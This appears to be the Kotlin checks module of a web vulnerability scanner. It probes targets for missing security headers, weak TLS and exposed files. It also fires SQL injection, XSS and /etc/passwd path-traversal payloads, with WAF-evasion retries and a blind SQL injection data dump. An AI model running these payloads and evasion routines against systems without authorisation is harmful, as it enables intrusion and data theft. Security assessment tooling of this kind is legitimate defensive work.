package com.hackrecon.app

object Checks {
    fun headers(target: String): List<Finding> {
        val r = Http.get(target)
        val out = ArrayList<Finding>()
        val want = mapOf(
            "strict-transport-security" to Severity.MEDIUM,
            "content-security-policy" to Severity.MEDIUM,
            "x-frame-options" to Severity.LOW,
            "x-content-type-options" to Severity.LOW,
            "referrer-policy" to Severity.LOW,
            "permissions-policy" to Severity.INFO
        )
        for ((k, sev) in want) {
            if (!r.headers.containsKey(k)) out.add(Finding(
                "Missing header: $k", sev,
                "Response lacks $k.",
                r.headers.entries.joinToString("\n") { "${it.key}: ${it.value.joinToString()}" }.take(1200),
                target,
                remediation = "Add the $k header."
            ))
        }
        r.headers["server"]?.firstOrNull()?.let {
            out.add(Finding("Server version disclosure", Severity.INFO, "Server header leaks version.", "Server: $it", target))
        }
        return out
    }

    fun tls(target: String): List<Finding> {
        val out = ArrayList<Finding>()
        if (!target.startsWith("https")) return out
        val r = runCatching { Http.get(target) }.getOrNull() ?: return out
        val cert = r.handshake?.peerCertificates?.firstOrNull() as? java.security.cert.X509Certificate ?: return out
        if (cert.notAfter.time < System.currentTimeMillis()) out.add(Finding(
            "Expired TLS certificate", Severity.HIGH, "Certificate expired.", "notAfter: ${cert.notAfter}", target))
        val bits = (cert.publicKey as? java.security.interfaces.RSAPublicKey)?.modulus?.bitLength() ?: 0
        if (bits in 1 until 2048) out.add(Finding("Weak RSA key", Severity.HIGH, "RSA $bits bits.", "keyBits=$bits", target))
        out.add(Finding("TLS certificate info", Severity.INFO, "Issuer: ${cert.issuerDN}", "notAfter=${cert.notAfter}", target))
        return out
    }

    private val paths = listOf(
        "/.git/HEAD" to "git", "/.env" to "dotenv", "/config.php.bak" to "backup",
        "/backup.zip" to "backup", "/wp-config.php.bak" to "backup", "/phpinfo.php" to "phpinfo",
        "/server-status" to "apache", "/.DS_Store" to "macos", "/.svn/entries" to "svn",
        "/robots.txt" to "robots", "/sitemap.xml" to "sitemap", "/crossdomain.xml" to "flash",
        "/actuator/health" to "spring", "/.well-known/security.txt" to "sec"
    )

    fun fileExposure(base: String): List<Finding> {
        val root = base.trimEnd('/')
        val out = ArrayList<Finding>()
        for ((p, kind) in paths) {
            val r = runCatching { Http.get(root + p) }.getOrNull() ?: continue
            if (r.code == 200 && r.body.isNotEmpty()) {
                val sev = when (kind) {
                    "git", "dotenv", "backup", "phpinfo", "apache", "svn", "spring" -> Severity.CRITICAL
                    "macos" -> Severity.MEDIUM
                    else -> Severity.LOW
                }
                out.add(Finding(
                    "Exposed file: $p", sev, "Sensitive endpoint returned 200 ($kind).",
                    r.body.take(600), root + p,
                    exploitable = sev == Severity.CRITICAL,
                    exploitKind = "exposure", exploitTarget = root + p,
                    poc = Poc.curl(root + p),
                    remediation = "Remove or restrict access to $p."
                ))
            }
        }
        return out
    }

    private val sqlErrors = listOf(
        "you have an error in your sql syntax", "mysql_fetch", "mysqli", "mysql_num_rows",
        "postgresql", "pg::syntaxerror", "psql", "microsoft ole db", "odbc sql server",
        "sqlexception", "ora-0", "oracle error", "sqlite_", "sqlite error"
    )

    fun sqli(target: String): List<Finding> {
        val out = ArrayList<Finding>()
        for ((p, v0) in extractParams(target)) {
            val hit = WafEvasion.tryWithEvasion(
                { v -> setParam(target, p, v) }, "$v0'", "sqli",
                { r -> sqlErrors.any { r.body.lowercase().contains(it) } }
            )
            if (hit != null) {
                val (v, r) = hit
                out.add(Finding(
                    "SQL injection (error-based) in param '$p'", Severity.CRITICAL,
                    "Quote injection produced DB error. Evasion: ${if (v != "$v0'") "yes" else "no"}.",
                    "payload: $v\n${r.body.take(500)}", setParam(target, p, v),
                    exploitable = true, exploitKind = "sqli", exploitTarget = setParam(target, p, v),
                    poc = Poc.curl(setParam(target, p, v)),
                    remediation = "Use parameterized queries."
                ))
                continue
            }
            val t = runCatching { Http.get(setParam(target, p, "$v0' AND '1'='1")) }.getOrNull()
            val f = runCatching { Http.get(setParam(target, p, "$v0' AND '1'='2")) }.getOrNull()
            if (t != null && f != null && kotlin.math.abs(t.body.length - f.body.length) > 20) {
                val dump = runCatching { BlindSqli.dump(target, p, v0) }.getOrNull() ?: ""
                out.add(Finding(
                    "SQL injection (boolean-based) in param '$p'", Severity.CRITICAL,
                    "True/false responses differ in length.",
                    "len(true)=${t.body.length} len(false)=${f.body.length}\n$dump", target,
                    exploitable = true, exploitKind = "sqli", exploitTarget = target,
                    poc = Poc.curl(setParam(target, p, "$v0' AND '1'='1")),
                    remediation = "Use parameterized queries."
                ))
                continue
            }
            val tb = runCatching { Http.get(setParam(target, p, "$v0' AND SLEEP(3)-- -")) }.getOrNull()
            val base = runCatching { Http.get(target) }.getOrNull()
            if (tb != null && base != null && tb.ms > base.ms + 2500) {
                out.add(Finding(
                    "SQL injection (time-based) in param '$p'", Severity.CRITICAL,
                    "SLEEP payload caused ${tb.ms}ms delay.",
                    "baseline=${base.ms}ms sleep=${tb.ms}ms", target,
                    exploitable = true, exploitKind = "sqli", exploitTarget = target,
                    remediation = "Use parameterized queries."
                ))
            }
        }
        return out
    }

    fun xss(target: String): List<Finding> {
        val out = ArrayList<Finding>()
        val marker = "rcn" + System.nanoTime().toString().takeLast(6)
        val payload = "<svg/onload=alert('$marker')>"
        for ((p, v0) in extractParams(target)) {
            val hit = WafEvasion.tryWithEvasion(
                { v -> setParam(target, p, v) }, v0 + payload, "xss",
                { r -> r.body.contains(marker) && !r.body.contains("&lt;svg") }
            )
            if (hit != null) {
                val (v, r) = hit
                out.add(Finding(
                    "Reflected XSS in param '$p'", Severity.HIGH,
                    "Payload reflected unescaped.", "payload: $v\nmarker '$marker' in body",
                    setParam(target, p, v),
                    exploitable = true, exploitKind = "xss", exploitTarget = setParam(target, p, v),
                    poc = Poc.curl(setParam(target, p, v)),
                    remediation = "Output-encode user input; add CSP."
                ))
            }
        }
        return out
    }

    fun lfi(target: String): List<Finding> {
        val out = ArrayList<Finding>()
        for ((p, _) in extractParams(target)) {
            val hit = WafEvasion.tryWithEvasion(
                { v -> setParam(target, p, v) }, "../../../../etc/passwd", "lfi",
                { r -> r.body.contains("root:x:0:0") || r.body.contains("root:*:0:0") }
            )
            if (hit != null) {
                val (v, r) = hit
                out.add(Finding(
                    "Local file inclusion in param '$p'", Severity.CRITICAL,
                    "Path traversal returned /etc/passwd.", r.body.take(600),
                    setParam(target, p, v),
                    exploitable = true, exploitKind = "lfi", exploitTarget = setParam(target, p, v),
                    poc = Poc.curl(setParam(target, p, v)),
                    remediation = "Whitelist allowed files; avoid user-controlled paths."
                ))
            }
        }
        return out
    }

    fun openRedirect(target: String): List<Finding> {
        val out = ArrayList<Finding>()
        val redirParams = listOf("next", "url", "redirect", "return", "dest", "target", "goto")
        for ((p, _) in extractParams(target)) {
            if (redirParams.any { p.lowercase().contains(it) }) {
                val u = setParam(target, p, "//evil.example.com/")
                val r = runCatching { Http.get(u) }.getOrNull() ?: continue
                val loc = r.headers["location"]?.firstOrNull() ?: ""
                if (r.code in 301..308 && loc.contains("evil.example.com")) {
                    out.add(Finding("Open redirect in param '$p'", Severity.MEDIUM,
                        "Redirected to external host.", "HTTP ${r.code} → $loc", u,
                        poc = Poc.curl(u), remediation = "Whitelist redirect targets."))
                }
            }
        }
        return out
    }

    fun cors(target: String): List<Finding> {
        val out = ArrayList<Finding>()
        val r = runCatching { Http.get(target, mapOf("Origin" to "https://evil.example.com")) }.getOrNull() ?: return out
        val acao = r.headers["access-control-allow-origin"]?.firstOrNull() ?: ""
        if (acao == "*" || acao == "https://evil.example.com") {
            out.add(Finding("Permissive CORS",
                if (acao == "https://evil.example.com") Severity.HIGH else Severity.LOW,
                "Access-Control-Allow-Origin reflects/wildcards.", "ACAO: $acao", target,
                remediation = "Restrict CORS to trusted origins."))
        }
        return out
    }

    fun methods(target: String): List<Finding> {
        val out = ArrayList<Finding>()
        val opt = runCatching { Http.request(target, "OPTIONS") }.getOrNull() ?: return out
        val allow = opt.headers["allow"]?.firstOrNull() ?: ""
        if (allow.isNotEmpty() && (allow.contains("PUT") || allow.contains("DELETE")))
            out.add(Finding("Dangerous HTTP methods enabled", Severity.MEDIUM,
                "OPTIONS reports PUT/DELETE allowed.", "Allow: $allow", target))
        return out
    }

    private val admins = listOf("/admin", "/admin/login", "/administrator", "/wp-admin",
        "/phpmyadmin", "/login", "/manager/html", "/cpanel", "/django-admin", "/actuator")

    fun adminPanels(base: String): List<Finding> {
        val root = base.trimEnd('/')
        val out = ArrayList<Finding>()
        for (p in admins) {
            val r = runCatching { Http.get(root + p) }.getOrNull() ?: continue
            if (r.code in 200..299 || r.code == 401 || r.code == 403) {
                out.add(Finding("Admin panel accessible: $p",
                    if (r.code == 200) Severity.MEDIUM else Severity.INFO,
                    "Endpoint responded ${r.code}.", "HTTP ${r.code}", root + p))
            }
        }
        return out
    }

    fun sqliForm(form: Form): List<Finding> {
        val out = ArrayList<Finding>()
        val body = form.params.joinToString("&") { "$it=1'" }
        val r = runCatching {
            if (form.method == "POST") Http.request(form.action, "POST", body)
            else Http.get("${form.action}?$body")
        }.getOrNull() ?: return out
        if (sqlErrors.any { r.body.lowercase().contains(it) }) out.add(Finding(
            "SQL injection in form (${form.params.joinToString(",")})", Severity.CRITICAL,
            "Form produced DB error.", "payload: $body\n${r.body.take(500)}", form.action,
            exploitable = true, exploitKind = "sqli", exploitTarget = form.action,
            poc = Poc.curl(form.action, form.method, body), remediation = "Use parameterized queries."
        ))
        return out
    }

    fun xssForm(form: Form): List<Finding> {
        val out = ArrayList<Finding>()
        val marker = "rcn" + System.nanoTime().toString().takeLast(6)
        val payload = "<svg/onload=alert('$marker')>"
        val body = form.params.joinToString("&") { "$it=$payload" }
        val r = runCatching {
            if (form.method == "POST") Http.request(form.action, "POST", body)
            else Http.get("${form.action}?$body")
        }.getOrNull() ?: return out
        if (r.body.contains(marker) && !r.body.contains("&lt;svg")) out.add(Finding(
            "Reflected XSS in form (${form.params.joinToString(",")})", Severity.HIGH,
            "Form reflected marker unescaped.", "payload: $body", form.action,
            exploitable = true, exploitKind = "xss", exploitTarget = form.action,
            poc = Poc.curl(form.action, form.method, body), remediation = "Output-encode."
        ))
        return out
    }

    fun paramFuzz(path: String): List<Finding> {
        val out = ArrayList<Finding>()
        for (p in Crawler.COMMON_PARAMS) {
            val u = "${path.trimEnd('/')}?$p=1"
            runCatching { sqli(u) }.getOrNull()?.let { if (it.isNotEmpty()) { out.addAll(it); continue } }
            runCatching { lfi(u) }.getOrNull()?.let { if (it.isNotEmpty()) { out.addAll(it); continue } }
        }
        return out
    }

    private fun extractParams(url: String): List<Pair<String, String>> {
        val q = url.substringAfter('?', "")
        if (q.isEmpty()) return emptyList()
        return q.split("&").mapNotNull {
            val i = it.indexOf('=')
            if (i < 0) null else it.substring(0, i) to it.substring(i + 1)
        }
    }

    private fun setParam(url: String, key: String, value: String): String {
        val base = url.substringBefore('?')
        val q = url.substringAfter('?', "")
        val pairs = q.split("&").filter { it.isNotEmpty() }.map {
            val i = it.indexOf('=')
            (if (i < 0) it else it.substring(0, i)) to (if (i < 0) "" else it.substring(i + 1))
        }.toMutableList()
        var replaced = false
        for (i in pairs.indices) if (pairs[i].first == key) { pairs[i] = key to value; replaced = true }
        if (!replaced) pairs.add(key to value)
        return "$base?" + pairs.joinToString("&") { "${it.first}=${it.second}" }
    }
}
